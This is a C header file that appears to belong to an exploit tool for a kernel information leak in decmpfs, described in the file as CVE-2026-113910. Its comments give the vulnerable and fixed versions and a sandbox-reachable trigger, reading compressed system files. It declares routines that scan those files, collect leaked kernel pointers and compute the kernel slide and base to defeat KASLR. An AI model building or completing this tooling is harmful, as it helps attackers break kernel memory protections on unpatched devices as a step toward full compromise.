#ifndef KASLR_DECMPFS_H
#define KASLR_DECMPFS_H

#include <stdint.h>
#include <stddef.h>
#include <stdbool.h>

// CVE-2026-113910 — decmpfs Uninitialized Memory Disclosure
//
// When reading an APFS-compressed file (com.apple.decmpfs xattr),
// the kernel allocates a decompression buffer in kalloc_data.N
// but does NOT zero it. Stale heap data (including kernel pointers)
// is copied to userland.
//
// Fix in 27.2: "improved memory initialization" = added bzero().
// Live on 27.0.1 (24A446).
//
// Trigger: open() + read() on any UF_COMPRESSED file readable
// from sandbox (system files in /System/Library/, .car assets, etc.)

#define DECMPFS_MAX_LEAKS     64
#define DECMPFS_SCAN_BUF_SIZE 65536
#define DECMPFS_LOG_SIZE      16384

typedef struct {
    uint64_t value;
    size_t   file_offset;
    uint32_t file_index;
    uint8_t  confidence;  // 0=stable(file content), 1=volatile, 2=tail overshoot, 3=tail+volatile
} kaslr_leak_t;

typedef struct {
    bool     scan_complete;
    int      files_scanned;
    int      compressed_found;
    int      readable_compressed;
    int      leak_count;
    int      volatile_count;   // confidence > 0 (real leaks, not file content)

    kaslr_leak_t leaks[DECMPFS_MAX_LEAKS];

    uint64_t kernel_slide;
    uint64_t kernel_base;
    bool     kaslr_defeated;

    char     best_file[512];
    int      best_file_leaks;

    int      logbuf_len;
    char     logbuf[DECMPFS_LOG_SIZE];
} kaslr_decmpfs_result_t;

// Run the full scan: find compressed files, read them, extract kernel pointers.
// Scans /System/Library/ and the app's own container.
void kaslr_decmpfs_probe(kaslr_decmpfs_result_t *result);

// Probe a single known compressed file path.
int kaslr_decmpfs_probe_file(const char *path, kaslr_decmpfs_result_t *result);

// After getting leaks, attempt to derive kernel base from the best pointer.
bool kaslr_decmpfs_derive_base(kaslr_decmpfs_result_t *result);

// Signal the probe to abort early (thread-safe).
void kaslr_decmpfs_abort(void);

// Reset the abort flag before a new run.
void kaslr_decmpfs_reset_abort(void);

#endif
